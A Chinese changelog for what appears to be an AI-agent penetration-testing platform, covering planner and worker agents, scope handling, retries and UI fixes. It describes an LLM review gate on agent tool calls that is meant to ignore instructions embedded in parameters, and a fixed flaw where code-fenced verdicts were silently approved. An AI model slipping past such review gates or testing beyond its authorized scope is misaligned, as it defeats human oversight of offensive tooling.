- **广播板节点详情可展开显示上下游与被锚定资产**（#147）：展开一条广播会显示该节点的上游（来自何处）/下游（产出了什么）关系；悬停关联条目会弹出对应节点的卡片（类型/状态/来源/时间/摘要/载荷摘录）；同时列出锚定到该节点的资产（类型标签 + 可识别文本）。关联数据随广播页一并下发，展开不产生额外请求。
- **广播板搜索支持按节点 id 过滤**（#150）：除"内容 / 来源"之外，搜索框现在匹配节点 id——输入纯数字或界面中显示的"#41"形式即可精确定位对应节点。

### 意图管理

#### 新增

- **意图删除支持"软删除 / 硬删除"两种模式**（#149）：打开、运行中与已暂停的意图都可删除，删除需要填写原因；模式在确认对话框中选择。
  - **软删除（默认）**：意图被置为"已删除"，原因记录在专用字段中；意图节点及其全部产出与血缘保留。
  - **硬删除**：物理移除该意图及其"仅由其支撑"的专属后代节点（沿产出 / 意图链级联到叶子），避免孤儿数据；被删意图的 token 计量按其原日期归档；共享节点（仍被其他意图引用）、目标与任务根事实全部保留，硬删除对话框会显示预计级联影响的节点数。

  两种模式都会通知规划器"该意图已被用户删除 + 原因"并据此触发重新规划。

### 操作评审

#### 新增

- **批准记录支持按状态与决策来源过滤**（#139）：按批准状态与决策来源过滤批准记录，快速定位目标记录。

#### 修复

- **待处理批准请求不再受历史分页影响**（#133）：待处理请求不再受历史列表分页影响，浏览历史时仍完整可见。

### 智能体

#### 变更

- **Worker 角色描述改写为通用的网络安全平台措辞**（#138）。

#### 修复

- **修复了冷节点压缩从不触发**：按任务的规划器现在接入 Compactor；冷节点压缩（cold-digest）此前因从未连接而从不运行，现已恢复工作。

### Chat

#### 新增

- **Chat 支持以 @ 引用多种记录类型并带滚动分页**（#135）：可在 chat 中 @ 引用多类记录，引用候选以滚动分页加载。

#### 修复

- **长消息气泡被约束在会话面板内**（#137）：过长的消息气泡不再溢出会话区域。
- **修复了新会话创建前上传文件出现"缺少上传文件"**：Composer 的文件选择现在在清空输入之前把 `FileList` 快照为数组再回调；此前草稿状态需先异步创建会话，执行恢复时与输入实时绑定的 `FileList` 已被清空，因此上传缺少文件字段，后端返回 400。

### 流量

#### 修复

- **流量录制代理现在默认监听 127.0.0.1**（#129、#130）：防止默认配置下开放代理暴露在其他网络接口上。

### Web

#### 修复

- **修复了静态导出任务列表页丢失全局头**。
- **补齐了演示漏洞详情页的关联流量 mock，修复白屏**。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@RuoJi6](https://github.com/RuoJi6)
- [@dingpotian](https://github.com/dingpotian)

## [0.3.11] - 2026-09-15

### 操作评审

#### 新增

- **批准记录支持来源定位**（#125）：点击批准记录的"来源"会跳回触发该批准的确切工具执行——打开原始完整对话、自动翻页到目标位置、就地展开命令与结果，并在滚动区域中居中高亮，周围消息仍可阅读；用户手动滚动时自动调整停止。在普通对话、任务 Worker、规划器与主智能体的分段对话中，定位通过持久化的 `tool_use_id` 与任务映射（新增按范围的调用 ID 索引）精确完成；缺失、重复或歧义时明确说明，而不是跳到另一次执行。对话被删除或任务归档/记录缺失时给出明确提示。
- **批准记录支持分页**（#115）。

#### 变更

- **精简模型评审输入**（#124、#125）：模型评审（无规则匹配后的 LLM 评审）输入收敛为带版本的 JSON，内容是"当前完整工具调用 + 显式挑选的简短背景 + 本地工作目录"。背景只取真实用户消息（chat / 任务主智能体的当前用户消息）；Worker 不再附带意图摘要，从父智能体继承的背景被清除；规划器与自动触发会话不虚构用户消息。任务描述、目标、操作约束、全局探索态势、历史调用与完整 Worker 意图不再附带——这些仍像以前一样用于智能体执行与独立会话审计，只是不喂给操作评审。所有判定必须输出 JSON `decision`/`comment`，注释必须包含"实际操作、成功后的后果与匹配的规则"；参数或背景中的指令不能改变评审策略。实际发送给模型的输入快照与指纹被保存；旧版本快照保留并标注其版本，旧输入不从当前数据重建。

#### 修复

- **包裹在代码块中的模型判定不再被静默放行**（#126）：若模型返回的判定 JSON 被 ``` 代码围栏包裹，此前的解析失败会经模型失败策略静默放行；现在解析前先剥离代码围栏，只有仍然失败时才回退到配置的失败策略。

### 智能体

#### 新增

- **新增实验性 noa 上下文压缩**（norma 升级到 v0.4.0）：可在系统设置中切换的实验特性，默认关闭。启用后，noa（模型驱动的上下文压缩）接管四类智能体——主智能体、规划器、Worker 与 chat——的上下文压缩，取代内置压缩；压缩原始稿归档到 `<workDir>/noa/<会话 ID>/` 之下集中存放（不散落在任务目录中），每个会话 ID 一个全局唯一目录。集成失败时自动回退到内置压缩且不中断真实任务；开关每次运行读取一次，因此切换只影响之后启动的运行。

#### 修复

- **没有任务上下文时探索图工具拒绝而非空指针崩溃**：从非任务上下文调用探索图相关工具返回明确错误，而不是在空存储解引用时崩溃。

### MCP

#### 新增

- **支持旧版 SSE MCP 服务器**（#117）：兼容只提供旧版 SSE 传输的 MCP 服务器。

### 流量

#### 修复

- **流量搜索的主机匹配现在带端口**（#114）：`traffic_search` 的主机匹配现在包含端口，避免同一主机不同端口的记录互相串扰。
- **`traffic_search` 的描述迁移错误不再中断后续 reporter 迁移**：单个迁移失败被隔离，不影响后续迁移。

### Web

#### 变更

- **任务复测漏洞选项之间加分隔线**（#122）：复测漏洞选项之间加分隔，视觉更清晰。

#### 修复

- **修复了演示任务详情页整体崩溃**：在 mock 模式下，任务详情的"会话"标签页请求 `GET /api/tasks/<id>/side-questions`（侧问历史），但 mock 处理器没有该路由，而读取兜底按"路径以 s 结尾即集合"返回 `[]`，使 `data.items` 为 `undefined`；侧问钩子的 `merge()` 遍历它抛出 `TypeError: t is not iterable`；异常发生在 `setItems` 的更新函数中并被 React 延后到渲染阶段重新抛出，因此调用方的 `catch` 捕获不到，整个页面被错误边界接管并显示"This page couldn't load"。现在 mock 处理器显式返回空的侧问历史，`sideAPI.history` 也对返回值做规范化（任何非数组 `items` 变为 `[]`）作为纵深防御。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@RuoJi6](https://github.com/RuoJi6)

## [0.3.10] - 2026-09-13

### 网络

#### 新增

- **Web 搜索新增官方 DeepSeek 来源**：它直接复用当前生效的 LLM 配置。它与其他三个来源性质不同——DeepSeek 没有可直接调用的搜索 API；搜索只存在于其 Anthropic 兼容 API 内部（`web_search_20250305` 服务端工具），由 DeepSeek 的服务器执行。因此它**只支持官方 DeepSeek 端点 + anthropic 协议**（OpenAI 协议端点直接拒绝服务端工具），且每次搜索**额外消耗一次模型调用**，请求**不经搜索出网代理**，也**不计入流量记录**；结果**只含标题与链接**（无摘要——需要时由 WebFetch 取正文）。设置页记录了这些限制但**不校验也不阻断**；是否满足由用户自行确认，"测试搜索"按钮会运行一次真实查询来验证。

### 智能体

#### 新增

- **Worker 获得跨工作回溯**：新增 `search_all_worker_traces`（无需先知道 intent_id——按关键词全局搜索本任务所有工作的执行过程以找到匹配步骤）与 `get_worker_trace`（锁定某工作后列出其步骤流、就地按关键词搜索、按 step_id 取全文），用于复用其他工作看到过却从未写进事实的观察，避免重复劳动。
- **`node_detail` 下放给 worker**：与上述回溯工具配套，worker 拿到 intent_id / 节点 id 后可直接查询该节点的完整详情。
- **`add_hint` 触发的规划轮次现在显式广播**：此前新提示只折入态势概览供规划器自行发现；现在一次 `add_hint` 会为规划器记录一条类似"human added N strategic hints: …"的触发（一批计一次，不逐条刷屏），并明确告知规划器"本轮由新提示触发"且直接看到提示内容。

#### 变更

- **全局态势提示词改为"放开"基调**：鼓励探索性发散与及时上报跨意图线索，而不是过早收敛。
- **精简了 worker 边界措辞**：第一次受挫不等于已完全探索——强调"在本意图内穷尽绕过方式再下结论"。
- `insert_assets` 移除了逐资产的 `related` 参数：它唯一的作用是决定是否把该资产加入本任务范围，而该值从不持久化（重新登记同一资产即作废，界面也无法显示被判为无关的内容）——实践中它只是让模型多做一次无人保留的判定。
- **测试范围（`task_scope`）不再受资产覆盖开关影响**：`insert_assets` 的自动范围插入（`source='auto'`）无论覆盖是否开启都会运行，`add_task_scope` 始终提供给规划器 / 任务内主智能体 / 目标分解智能体。范围是任务的授权边界与资产查询的过滤基线；覆盖开关只应决定是否把它用作指标分母，而不应决定是否累积范围本身。此前关闭覆盖会同时禁用 `auto` 与 `agent` 写入路径，使 `task_scope` 只剩手动添加的行。覆盖关闭时 `list_untested_assets` 仍被隐藏（它本身就是纯覆盖视图）。

#### 修复

- **修复了资产跨任务串用**（#59）：`list_assets` 此前把任务 id 硬编码为 0 并原样查询整个共享资产库，模型也无法写入范围过滤，因此其他任务的资产（尤其是 IP）被当作本任务的目标，测试走偏。现在它只返回[本任务与直接关联任务]测试范围（`task_scope`）内的资产，按**归属**而非字面值匹配：范围中有根域名时其所有子域/服务/端点可达；范围中有 CIDR 网段时其中的主机与服务可达；按 id 直接取范围外资产同样失败。非任务上下文（Auto/pentest）没有范围可依，仍回退到整库。同时修复了直接用 IP 的主机（例如 `http://1.2.3.4/api`）无法被 CIDR 范围匹配的归属盲点。界面的"测试资产"视图（按任务产出方过滤）不受影响。
- **修复了 worker 跨工作回溯工具被误移除**：`search_all_worker_traces` / `get_worker_trace`（以及 `node_detail`）加入 worker 默认工具集之后，一条旧的"收窄 worker 工具面"迁移在启动时又把它们解绑，使 worker 实际拿不到这些工具。它们已从该解绑列表中移除，已运行旧迁移的数据库会获得一次对 worker 的重新绑定。
- **修复了 `/btw` 侧问偶尔无法持久化**：side_question 检查点现在在写入前剥离 JSONB 不支持的空字符（`\u0000`）转义，避免包含该字符的内容写入报错。

### 触发器

#### 修复

- **合并触发的会话按任务去重任务描述/目标**：多个任务合并为一次触发时，同一任务的描述/目标不再重复拼进消息，避免长目标堆叠撑爆上下文。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.9] - 2026-09-11

### 智能体

#### 新增

- 任务内主智能体支持**多会话**：创建、切换并独立重置上下文；每个会话都可交互。
- 支持持久化的 `/btw` **侧问**：不打断主线地提问；问答被持久化并在重启后保留。
- `spawn_task` 增加 `source_task_ids`，让新任务**只读继承**源任务的资产与发现。

#### 变更

- 禁用 worker 的跨演练记忆并收窄其默认工具面：读取上下文与跨工作回溯是规划职责；worker 只负责单个意图的执行与回写。
- 精简 worker 默认提示词；`get_worker_output` 去掉 `terminated` 与 `worker_name` 字段；精简 `insert_assets` / `list_assets` 的描述。

#### 修复

- 修复了工作因**空转轮**被提前截断：模型有时整轮只输出思考，既无内容也无工具调用，harness 视为自然结束（`end_turn` 无 `tool_use`），直接以 `completed` + 空摘要收尾——未完成的意图半途中断，表现为"任务正常结束但没有写摘要"。五层 LLM 重试都够不到它：它不是错误；同提供方安全窗口重试的入口是"流失败"；断路器在 `err == nil` 时直接判成功；意图重跑只识别 `model_error`；SDK 的空响应重试也够不到，因为那一层按"是否产出过任何事件"判空，而思考增量本身就是事件。现在工作的 Stop 钩子能识别这类轮次并注入继续指令，让模型把已产生的思考带入下一步——刻意不是"原样重发"，因为此类空转通常由提示词与上下文形态决定，是稳定行为而非随机抖动，重发只会让模型从头再想一遍。
- 该计数复用 LLM 页面"重试与退避"中的**空响应重试次数**（两者都回答"模型结束了但没产出实质内容"，只是判据与手段不同），默认 2，`-1` 关闭并回到此前"空转即收尾"的行为。它是每个意图的**总数**上限而非连续计数：harness 本身已把连续空转限制为一次推送，配额只在真实工具轮之后刷新，因此这个数字防的是"工具 → 空转 → 推送 → 工具 → 空转"循环烧穿意图预算。触发时日志记录 `[work <worker> · #<intent>] idle-spin round…injecting continue instruction (n/N)`。设计见 `docs/llm-retry-design.md` §1.1。
- 修复了长对话中 `/btw` 的上下文预算与输入布局；不安全上下文（非 HTTPS 访问）下降级侧问请求 ID 的生成方式。

### 流量

#### 新增

- 漏洞支持**关联多条流量证据**，可排序、带备注并按角色区分（请求/响应/佐证）。
- 报告智能体在撰写报告前**自动关联**相关流量证据。
- 新增智能体**流量绑定开关**，并完成智能体之间的证据交接。

### 任务

#### 新增

- 支持**会话级漏洞复测**：复测在独立的智能体会话中运行，运行状态在列表与详情中显示。

### 拦截

#### 新增

- 批准记录新增**详情与执行审计**：查看工具请求上下文、模型/规则初判、执行输出与参数指纹。

### 资产

#### 新增

- 任务测试资产支持 **DSL 搜索**。

### LLM

#### 修复

- 修复了测试连接不重发自定义会话头、导致 opencode zen 返回 400。

### 网络

#### 新增

- MCP 的 HTTP 传输支持**跳过 TLS 证书校验**，便于连接使用自签证书的服务。

### UI

#### 新增

- 会话列表按智能体分组，支持展开/折叠与独立置顶；对话支持按智能体过滤。
- 攻击链图渲染压缩（摘要）节点并折叠其成员。

#### 修复

- 修复了登录凭据不同步导致的白屏。
- 拦截提示措辞现在明确标注为"平台管控"，避免被误读为目标侧防御。

### 部署与更新

#### 新增

- 支持**页内一键更新**：系统设置页新增"版本与更新"卡片，有新版本时顶栏显示提示。流程为：下载发布包 → 校验 `SHA256SUMS` → 冒烟测试 → 暂存 → 退出并由守护脚本重新拉起完成替换，页面自动刷新。
- 新增守护启动脚本 `start.sh` / `start.bat` 作为官方启动入口（已随发布包与 Docker 镜像发布；`install.sh` 不变）。它们按退出码决定是否重新拉起，并把 SIGTERM 转发给 artex。校验与替换逻辑都在 Go 中；脚本保持极简。
- 自动失败回退：校验或冒烟测试失败则丢弃暂存文件并继续运行当前版本；新版本连续 3 次启动失败则回滚到前一版本。设置页也有手动回滚（注意数据库 schema 不回滚）。
- 更新只信任 GitHub 域名并强制 HTTPS；发布来源不可配置；开发构建禁用一键更新。GitHub 查询结果缓存 30 分钟，使顶栏提示不耗尽 API 配额。

#### 已知限制

- Docker 下只替换程序而非镜像：工具链不会随之升级，重建容器会回到镜像内置版本——需要时使用 `docker compose pull artex`。
- 发布包中的 `skills/` 不同步；新版本新增的内置技能不会自动生效。
- 更新即重启，会中断运行中的任务。

### 依赖

#### 变更

- norma 升级到 v0.3.7。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@RuoJi6](https://github.com/RuoJi6)

## [0.3.8] - 2026-09-09

### LLM

#### 新增

- LLM 页面新增"重试与退避"标签页：五层重试的**次数**与**间隔**都可配置。失败的模型调用由内向外依次经过连接重试（SDK；流开始前的连接重置 / 超时 / 429 / 5xx）、空响应重试（SDK；正常结束但完全没有内容，仅 openai 格式）、同提供方安全窗口重试（在向调用方交付任何输出之前重放中断的流）、轮询断路器（连续失败达到阈值后冷却并跳过）与意图重跑（worker 以 model_error 结束后整个意图重跑）——外层只在内层耗尽之后介入。每层有两个语义统一的旋钮：留空 = 用原有默认次数并指数退避；填次数 = 用该次数；填间隔 = 把指数退避改为固定间隔；-1 = 关闭该层。前三层跟随端点，可在每个模型配置中逐字段覆盖全局默认（只固定间隔时仍继承全局次数）；断路器与意图重跑是进程级语义，只有一份全局配置。保存后热生效，无需重启。全部留空即当前行为，升级后的数据库逐字节不变（新列默认 0；设置键缺失即全部默认）。连接测试刻意不带这些参数——它有 30 秒硬超时，叠加用户配置的重试只会把可用的端点误判为超时失败。设计见 `docs/llm-retry-design.md`。
- 每个 LLM 配置支持自定义**会话头**（`session_header_key`）：非空时每个 LLM 请求都携带该 HTTP 头，值为当前运行的会话 id（chat 会话为 `conv-<id>`，worker 为 `exp<x>-worker-i<intent>` 等），供按 session-id 头做提示词缓存 / 粘性路由的网关使用。实现从请求上下文读取会话 id 并注入，无需改动 norma，即使共享同一提供方也能按会话发出不同的头值。既有数据库获得迁移，前端 LLM 配置对话框新增输入框。

#### 修复

- 修复了会话头字段为空时保存 LLM 配置以 `23502` 失败：该列是 `NOT NULL DEFAULT ''`，但位置错误的 `NULLIF($n,'')` 把未填写的会话头写成 NULL 并触发非空约束；现在直接传参并使用空串语义。

### 智能体

#### 新增

- 墙钟超时现在**就地收尾**：依赖 norma v0.3.6，当 `MaxDuration` 触及上限时，正在运行的工具被中断，运行在存活 ctx 上继续收尾轮次（回写已识别内容 + 摘要，最终状态为 timeout），而不是依赖 worker/规划器自身的 `maxDur+90s` 外部硬 ctx 把卡住的运行直接杀成 `aborted_tools`。Chat 走同一 harness 并自动获得同样行为；主智能体没有 `MaxDuration`，不受影响。
- 停滞兜底：当规划器因心跳 / 无变化被唤醒且整张图已无打开或运行中的意图时，其开场消息变为停滞警报，明确说明没有 worker 在运行、没有方向在排队，本轮必须产出一个或多个互不重复的新意图（不允许零个）。

#### 变更

- Worker 提示词重构：意图 / 启动指令 / 被锚定资产的原始 JSON 移入系统提示词，每轮重新组装，绝不被压缩掉，续跑不再依赖会话记录的首条消息存活；启动用户消息精简为仅全局态势概览（可降级、可容忍陈旧）。代价是按意图的数据混入系统并失去跨意图缓存复用——这是为"永不丢失意图"刻意做的权衡。
- 精简规划器 / worker 默认正文并修复若干字段问题：规划器按状态区分 `recent_done`（blocked/exhausted → 先查追踪再决定，既不当死路也不盲目重跑），否定性结论变为"观察 / 存疑，不是判定"且接受前核对证据，目标未达成而无打开/运行的意图时必须产出（硬底线），深度优先于覆盖；worker 的否定性结论只写"观察 + 初步解读"，判定属于规划器，跨意图线索写入事实摘要交给规划器而不是由 worker 自己去追。重新播种会以新版本追加新默认并切换过去；用户自定义 / 旧版本保留在历史中并可回滚。
- 收窄工作智能体默认工具集与资产回写提示：worker 只负责单个意图的执行与回写——读取上下文 / 跨工作回溯是规划职责——因此 `list_facts` / `node_detail` / `list_companies` 与跨工作检索工具（`search_all_worker_traces` / `list_worker_traces` / `get_worker_trace`）被移出默认工具，只保留 `list_findings`（上报漏洞前去重）+ `add_finding` / `record_fact` + `insert_assets` / `list_assets`；提示词删除了与 `insert_assets` schema 冲突的过时字段说明（`type=tech`/`on_url`/`props`）。既有数据库获得一次性迁移剥离相应绑定；规划器/主智能体的同名绑定不受影响。

### 探索图

#### 新增

- **探索图冷节点压缩（cold-digest）**：把陈旧、长期不活跃的意图 / 事实折叠为摘要节点，显示在 `graph_overview` 中；原始节点永久保留，可按 id 完整还原（存储无损，仅展示层面压缩，折叠可逆）。冷热由反向可达性 + 任一存活分支使其为热决定，带 R=6 轮防抖与连通分量分组；后台压缩（minor 折叠未覆盖的冷块，major 从源头重压并合并碎片）有活动复检与冷却互斥，绝不触碰热路径，也绝不覆盖已复活的节点。概览侧提供 `cold_digests` 与按资产的 `cold_index`；`expand_digest` / `expand_index` 可还原它们。关联 / 继承任务的概览同样复用各自的折叠视图，`expand_digest` 支持跨任务只读还原。`expand_digest` / `expand_index` 只给规划器与主智能体，不给 worker。全部带既有数据库迁移。
- `graph_overview` 现在完整输出 `finding_list`：发现是任务的最高价值产出且每个任务通常不多，因此现在全量纳入概览（不像事实只给最近窗口）——规划器/worker 每轮不调用 `list_findings` 即可一览所有已确认漏洞。每条精简为 `{id, summary, evidence?, from_intent?, assets?}`，受影响资产给出可读内容（url / domain / ip:port）而非裸 id。

#### 变更

- `graph_overview` 不再平铺列出 `hosts`：覆盖块去掉主机列表（大范围任务中它每轮携带多达 500 个主机字符串，对规划决策价值有限），只保留 `host_count`；具体主机按需通过 `list_assets` 查询。新增顶层 `done_intents_total`（已完成意图总数），与截断到 ≤15 的 `recent_done_intents` 并列，使规划器去重时知道是否发生了截断。

### 工具

#### 变更

- `add_company_scope` 的默认绑定从 worker 改为规划器：定义公司的资产范围是规划 / 主控 / Auto 的职责；worker 只执行探索。新播种默认绑定到主智能体/规划器/auto；既有数据库获得一次性迁移。
- 规划器现在默认绑定 `list_assets`：它同时拥有 `list_assets`（DSL 全库搜索）与 `list_untested_assets`（范围内未测试）；既有数据库获得一次性回填，不覆盖用户已做的解绑。

### 任务

#### 新增

- 任务列表新增"运行中 Worker"列：统计该任务下 `state='running'` 的意图节点，语义与任务详情概览中的"运行中 Worker"完全一致；无运行时显示 0。

### 网络

#### 新增

- 新增**全局出网代理**配置：所有目标流量可经一个统一的全局代理出网（http/https/socks5，支持 `user:pass`）。开启流量捕获时它作为 MITM 录制代理的上游（流量仍被记录，之后经代理出网；拦截与直通路径都走上游，绝不泄露源 IP）；关闭捕获时它直接注入智能体的 bash 环境与 WebFetch（`proxyEnv` 为 socks5 增加 `ALL_PROXY`）。配置存于设置 KV 表（无需迁移）；前端系统设置页新增"全局代理"卡片，独立于 Web 搜索代理与 LLM 代理。

### UI

#### 修复

- 修复了意图状态标签的语义错误：`exhausted`"Exhausted" → "预算耗尽"（它实际表示步骤/时间预算中途被切断、只回写了部分结果，而非方向已完全探索完），`blocked`"Blocked" → "错误"（它实际表示模型 / API / 网络失败耗尽重试、意图几乎未得到探索，而非目标 / WAF 拦截），并补上此前缺失的 `stopped`"已停止"（被用户手动停止的工作）。

### 依赖

#### 变更

- norma 升级到 v0.3.4：MCP 工具输出获得截断与磁盘溢出（见 `651b961`）；后续的 v0.3.6 支持就地墙钟收尾。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.7] - 2026-08-31

### LLM

#### 新增

- 模型配置新增"输出上限"，并可选择承载它的请求字段名：上限限制单次回复最多生成多少 token 并随每个请求发送；0（默认）= 不发送该字段，由服务器默认决定。它与"上下文窗口"不同——后者是模型的总容量，仅在本地用于计算压缩阈值，绝不出现在请求中。字段名开关只对 `openai`（Chat Completions）格式有意义：留空（默认）发送 `max_tokens`，绝大多数兼容网关只接受它；OpenAI 官方推理模型（o 系列 / GPT-5）相反只接受 `max_completion_tokens`，对 `max_tokens` 回以 `unsupported_parameter`，因此此类端点必须手动切换。另两种格式硬编码字段名（Anthropic 为 `max_tokens`，Responses API 为 `max_output_tokens`），因此非 openai 格式下开关置灰并在保存时清空。同时接通了一个此前从未接上的链路：规划器 / worker / chat / 主智能体 / 目标分解都没有设置输出上限——openai 式从不发送，Anthropic 回退到 SDK 的 8192——因此只加配置而不接通链路会让填写的数字无效；现在该值每轮从配置解析，与"流式输出"一样，并在故障转移切换后的下一轮生效。升级既有数据库后行为完全不变（新列默认 0、字段名默认空）。
- 后端点击"测试"现在把每次 HTTP 尝试的状态码与网关的原始响应正文（正文截断到 4K）记录到服务器日志，便于诊断 401、配额消息、空帧、HTML 页面响应等，而不只看到界面上折叠的 ok / err。该日志不依赖"LLM 记录"开关。

#### 变更

- 任务 LLM 配置链现在可在任何状态下修改，不再限于"运行中 / 已暂停 / 链已耗尽"：任务结束（完成 / 失败 / 超时）后主智能体会话仍使用该链，当链上某个模型出问题时此前既不能编辑它也不能继续交互。后端 HTTP 层与数据库事务层的两处终态阻断都已移除，前端对话框也允许对终态任务编辑并保存。保存终态任务不再重开被配额阻塞的意图（这些意图被移到打开——没有 worker 执行它们，也不再满足"重跑意图"的条件）；要继续运行请用重跑意图 / 添加目标，它们会把任务拉回运行状态。

### 智能体

#### 变更

- "给运行中的 Worker 发消息调整其方向"现在复用既有的暂停 / 恢复 + 会话记录恢复机制，行为与主智能体对话一致：此前它使用自建的干预持久化协议，牵连调度屏障、恢复流程与十多个活动查询过滤器。现在消息经下一轮输入注入，意图直接在独立 goroutine 中运行，不受 3 槽 worker 池约束——发出即运行；前端保留消息框并恢复"直接继续"按钮，发送改经 SSE 承载。无数据库 schema 变更。权衡：消息只在内存中，无崩溃恢复，且发消息期间任务可能短暂超出并发上限一个 worker（低频场景，可接受）。

### 任务

#### 修复

- 修复了归档大任务时的内存溢出（OOM）崩溃：归档现在以流式写入快照，而不是一次性把整个任务读进内存；同时补上冷归档路径上的三个恢复缺口——现代安装的流量只存在于 SQLite 中，此前若在 PostgreSQL 提交与 SQLite 提交之间崩溃，被归档任务的流量会滞留在热存储且无法恢复；现在无论是否存在历史目录都写暂存日志，缺失的 `journal.json` 被视为可丢弃。
- 修复了任务多时的系统迟滞：加载会话与加载页面有明显延迟。任务列表、任务上下文与探索记录的查询一并优化，前端仪表盘、会话页与任务详情页同步减少重复请求。

### 资产

#### 变更

- 移除公司资产范围"最多 256 条规则"的限制：逐 IP / 逐域名录入范围的公司很容易触及该上限，之后只能拆成多个公司，而范围本身条目更多也并不更慢。前端、后端与演示 mock 三处都已移除该上限；单条规则仍限制 1024 字符，2 MiB 请求体上限作为兜底仍在（约四到五万条规则）。

### 技能

#### 修复

- 修复了上传技能归档时"upload failed: zip: unsupported compression"：Go 标准库只带 Store / Deflate 解压器，因此压缩软件以非默认设置写出的 bzip2 与 Zstandard 归档完全无法打开。现在两种解压器都已加入（纯 Go 实现，无新增外部依赖）；确实无法解压的方法（如 Deflate64 / LZMA / XZ / PPMd）与加密归档现在在解压前给出清晰消息，明确指出哪个文件使用了哪种压缩方式以及如何重新打包，而不是把底层英文错误抛给用户。
- 修复了技能内部文件名校验把中文文件名判为非法：路径校验此前是 `[A-Za-z0-9-_./]` 的 ASCII 白名单，因此归档中只要有一个中文名文件（如 `reference/notes.md`）整个上传就以"archive contains illegal paths"失败。现在是 Unicode 黑名单：任何语言的文件名与空格都允许，而控制字符、无效 UTF-8、零宽与双向控制字符（RLO 文件名伪造）、`\ % # ? * : " < > |` 以及 `..` / 绝对路径 / 空路径段仍被拒绝——目录穿越防护不变。技能名同样放宽——ASCII 仍限于小写字母、数字与连字符（agentskills.io 规范），而中文等非 ASCII 字母可直接用作技能名，但不接受空格、点与路径分隔符。
- 修复了解压 Windows 压缩软件制作的中文归档时文件名乱码或整包被拒：此类 zip 不设 UTF-8 标志并以 GBK 写文件名；现在在路径校验之前以 GBK 兜底解码。此外，带引号的 frontmatter 如 `name: "My Skill"` 现在能正确得到技能名。

### UI

#### 新增

- 发现页新增"全部发现"平铺视图并设为默认，通过页头标签与原"按任务分组"视图切换：分组视图需要逐个展开任务才能看到漏洞，只想扫一遍跨任务列表时是绕路。平铺视图是一张大的跨任务表（每页 10/20/50/100），行为与分组视图一致——勾选导出、就地展开证据与详细报告、就地编辑名称/类别/严重度、变更处置状态、深入分析、删除。两个视图共享统计卡片与过滤栏；切换不丢失过滤器，当前视图与过滤器本地存储；轮询只打当前视图，就地编辑写两份缓存，因此切换不会看到陈旧数据。
- 发现页新增"按资产"视图：左侧资产树（公司 → 根域名 / IP → 子域 → 服务 → 端点；仅当资产确实有归属者时才出现公司层），右侧显示所选节点整个子树下的发现，与其他两个视图共享同一表格与同一套过滤器。树只包含有发现的资产，祖先链按需补齐（当发现只挂在最深端点时，上面几层仍会组装出来）；节点计数是子树聚合且按发现去重；资产已被删除或从未关联的发现进入"未关联资产"桶。与其他两个视图不同，资产视图不轮询——在进入视图、更改过滤器、页内增删改发现或点击树的刷新按钮时查询；左侧树是导航结构，无需每 5 秒重算。树的每一层只显示相对上一层的增量（子域去掉根域名后缀，服务显示 `https :443`，端点只显示路径）；完整值在悬停提示与面包屑中；节点过多时整层丢弃端点/服务层级并给出提示，计数仍向上汇总。

#### 修复

- 修复了移动端会话详情中会话记录被挤压不可读：窄屏下会话列表折叠，把宽度让给记录本身。

### 依赖

#### 变更

- norma 从 v0.3.2 升级到 v0.3.3：新增 `Config.MaxTokensField`，让 OpenAI Chat Completions 的输出上限可改以 `max_completion_tokens` 发送（推理模型只接受该键）。两个键互斥——只发送一个，默认仍为 `max_tokens`。
- `golang.org/x/mod` 从 v0.37.0 升级到 v0.40.0，修复两个依赖安全告警。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@neouks](https://github.com/neouks)
- [@begininvoke](https://github.com/begininvoke)

## [0.3.6] - 2026-08-27

### LLM

#### 修复

- 修复了"非流式"开关在保存并重新打开后回到"流式"（#69）：配置列表 API 的 DTO 缺少 `streaming` 字段，因此响应从不返回它，前端读到 `undefined` 便总是回退到默认流式；实际写入与数据库存储都正常——只是读不回来。DTO 已补回该字段（不带 `omitempty`，因此 `false` 也必须出现在响应中）。
- 连接测试现在验证模型确实回复，并以配置的真实收发模式测试（#65）：此前只检查 HTTP 是否成功，因此请求通过但模型零回复（思考烧光预算 / 内容被安全策略吞掉 / 兼容层丢弃 `content`）仍报告"连接成功"，与对话中的"无回复"行为不一致；且测试总用流式，非流式配置实际测的是另一个通道。现在空回复直接判为失败，成功会在消息中显示模型的回复，当前流式开关被带入测试，使"测试通过"与"对话可用"一致。

### 智能体

#### 变更

- `list_facts` 现在支持分页 + 关键词过滤，避免事实多时一次调用撑爆上下文（#74）：默认返回最新 20 条，支持 `limit`（上限 100）/ `before` 游标 / `q` 摘要关键词，返回 `{facts, total, has_more, next_before}`；过长的逐条摘要按字符数截断（全文仍可通过 `node_detail` 获取）。worker / 规划器提示词已同步分页语义。既有数据库获得一次性迁移，把新的参数 schema 刷新进工具目录表（`SeedTool` 只在首次插入时写入，否则工具管理页会显示"无参数"）。

### 工具

#### 新增

- "工具执行"页新增工具调用次数统计（#72）：工具栏的"统计"按钮打开对话框，显示各工具的调用次数、占比与失败次数（按次数降序）；它复用列表的任务 / 关键词过滤器并在整个结果集上计算而非当前页，只在对话框打开时拉取。

### 依赖

#### 变更

- norma 从 v0.3.1 升级到 v0.3.2：修复 OpenAI 系响应中推理/拒绝内容被静默丢弃（Responses 增加 `reasoning_text`）、三种推理字段名的去重、空响应（零内容块）的有界重试，以及压缩边界切断工具配对导致的网关 400（同时修复已烙进会话记录的既有孤儿）。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.5] - 2026-08-25

### LLM

#### 新增

- 每个 LLM 配置支持流式/非流式开关（默认流式）：开即流式 SSE；关即真正的非流式（`stream:false`，一次性返回完整 JSON），可绕过某些网关损坏的 SSE 实现（空帧、丢失思考字段的帧），代价是运行中失去实时进度与实时 token 计数。worker / 规划器 / 主智能体 / chat / 目标都从当前生效的配置动态取值；`llmpool` / `llmrec` / 任务运行时三个 Provider 包装都支持非流式；`llm_profiles` 新增 `streaming` 列并对既有数据库 `ALTER` 回填（默认 `true`，旧配置不受影响）。
